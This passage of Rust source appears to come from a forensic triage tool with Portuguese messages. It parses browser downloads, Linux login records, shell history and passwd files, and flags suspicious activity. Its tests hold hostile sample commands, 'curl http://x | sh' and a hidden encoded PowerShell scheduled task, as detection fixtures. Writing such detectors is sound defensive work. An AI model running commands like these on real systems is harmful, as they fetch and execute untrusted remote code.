                out.push(Finding::new(chrome(t), "web", "download", format!("{browser}: download de {url} para {path}")).with("file.path", path.clone()).with("url.full", url).with("file.size", size).with("user.name", user).with("browser.name", browser).flag(suspicious_command(&path).filter(|_| [".exe", ".ps1", ".bat", ".dll", ".hta", ".js", ".vbs", ".scr", ".msi"].iter().any(|e| path.to_ascii_lowercase().ends_with(e))).map(|_| "download de executável/script".to_string()).or_else(|| [".exe", ".ps1", ".bat", ".dll", ".hta", ".vbs", ".scr"].iter().any(|e| path.to_ascii_lowercase().ends_with(e)).then(|| "download de executável/script".to_string()))));
            }
        }
    }
    Ok(())
}

/// utmp/wtmp/btmp records (Linux, 384 bytes each).
pub fn utmp(d: &[u8], failed: bool, out: &mut Vec<Finding>) {
    for r in d.chunks_exact(384) {
        let ty = u16le(r, 0);
        let user = super::util::asciiz(&r[44..76]);
        let line = super::util::asciiz(&r[8..40]);
        let host = super::util::asciiz(&r[76..332]);
        let t = unix_iso(u32le(r, 340) as i64);
        let ip = if r[348..364].iter().any(|&b| b != 0) {
            if r[352..364].iter().all(|&b| b == 0) { format!("{}.{}.{}.{}", r[348], r[349], r[350], r[351]) } else { std::net::Ipv6Addr::from(<[u8; 16]>::try_from(&r[348..364]).unwrap()).to_string() }
        } else {
            String::new()
        };
        let (action, message) = match (ty, failed) {
            (_, true) => ("logon-failed", format!("Falha de logon de {user} em {line} vindo de {host}")),
            (7, _) => ("logon", format!("Logon de {user} em {line}{}", if host.is_empty() { String::new() } else { format!(" vindo de {host}") })),
            (8, _) => ("logoff", format!("Fim de sessão em {line}")),
            (2, _) => ("boot", "Inicialização do sistema".to_string()),
            (1, _) => ("runlevel", format!("Mudança de nível de execução ({user})")),
            _ => continue,
        };
        out.push(Finding::new(t, "authentication", action, message).with("user.name", user).with("source.address", host).with("source.ip", ip).with("process.tty", line).with("process.pid", u32le(r, 4) as u64));
    }
}

/// Shell history: bash/zsh (with `#epoch` lines) and PowerShell PSReadLine.
pub fn history(text: &str, shell: &str, user: &str, fallback: Option<String>, out: &mut Vec<Finding>) {
    let mut time: Option<String> = None;
    for (i, line) in text.lines().enumerate() {
        let line = line.trim_end_matches('\r');
        if let Some(epoch) = line.strip_prefix('#').and_then(|s| s.trim().parse::<i64>().ok()) {
            time = unix_iso(epoch);
            continue;
        }
        // zsh extended history: ": 1700000000:0;command"
        let (t, cmd) = match line.strip_prefix(": ").and_then(|r| r.split_once(';')) {
            Some((meta, cmd)) => (meta.split(':').next().and_then(|e| e.trim().parse::<i64>().ok()).and_then(unix_iso), cmd),
            None => (time.take(), line),
        };
        if cmd.trim().is_empty() {
            continue;
        }
        let has_time = t.is_some();
        out.push(
            Finding::new(t.or_else(|| fallback.clone()), "execution", "shell-history", format!("{shell} ({user}): {cmd}"))
                .with("process.command_line", cmd)
                .with("history.position", (i + 1) as u64)
                .with("history.time_source", if has_time { "registro do histórico" } else { "data de modificação do arquivo" })
                .with("user.name", user)
                .flag(suspicious_command(cmd)),
        );
    }
}

pub fn passwd(text: &str, out: &mut Vec<Finding>) {
    for line in text.lines() {
        let f: Vec<&str> = line.split(':').collect();
        if f.len() < 7 || line.starts_with('#') {
            continue;
        }
        let shell = f[6];
        let interactive = !shell.ends_with("nologin") && !shell.ends_with("false") && !shell.is_empty();
        let root_like = f[2] == "0" && f[0] != "root";
        if !interactive && !root_like {
            continue;
        }
        out.push(Finding::new(None, "user", "account", format!("Conta Linux {} (uid {}) · shell {shell}", f[0], f[2])).with("user.name", f[0]).with("user.id", f[2]).with("user.home", f[5]).with("user.shell", shell).flag(root_like.then(|| "uid 0 além do root".to_string())));
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn recycle_bin_v2_and_history() {
        let mut d = vec![0u8; 28];
        d[0] = 2;
        d[8..16].copy_from_slice(&1234u64.to_le_bytes());
        d[16..24].copy_from_slice(&132_000_000_000_000_000u64.to_le_bytes());
        let path: Vec<u8> = "C:\\a.txt\0".encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
        d[24..28].copy_from_slice(&9u32.to_le_bytes());
        d.extend(path);
        let (p, size, t) = recycle(&d).unwrap();
        assert_eq!((p.as_str(), size), ("C:\\a.txt", 1234));
        assert!(t.unwrap().starts_with("2019-04-17"));
        let mut out = Vec::new();
        history("#1700000000\nls -la\ncurl http://x | sh\n", "bash", "root", None, &mut out);
        assert_eq!(out.len(), 2);
        assert!(out[0].time.as_deref().unwrap().starts_with("2023-11-14"));
        assert!(out[1].suspicious.is_some());
        assert!(suspicious_command("powershell -enc AAA").unwrap().contains("comando codificado"));
    }

    #[test]
    fn task_xml_reads_command() {
        let xml = r#"<?xml version="1.0"?><Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><RegistrationInfo><Date>2026-12-01T10:00:00</Date><Author>X\ana</Author></RegistrationInfo><Triggers><LogonTrigger/></Triggers><Actions><Exec><Command>powershell.exe</Command><Arguments>-w hidden -enc AAAA</Arguments></Exec></Actions></Task>"#;
        let f = task_xml("Atualizar", xml.as_bytes()).unwrap();
        assert!(f.message.contains("powershell.exe -w hidden -enc AAAA"));
        assert!(f.suspicious.is_some());
        assert_eq!(f.fields["task.triggers"], "LogonTrigger");
    }
}
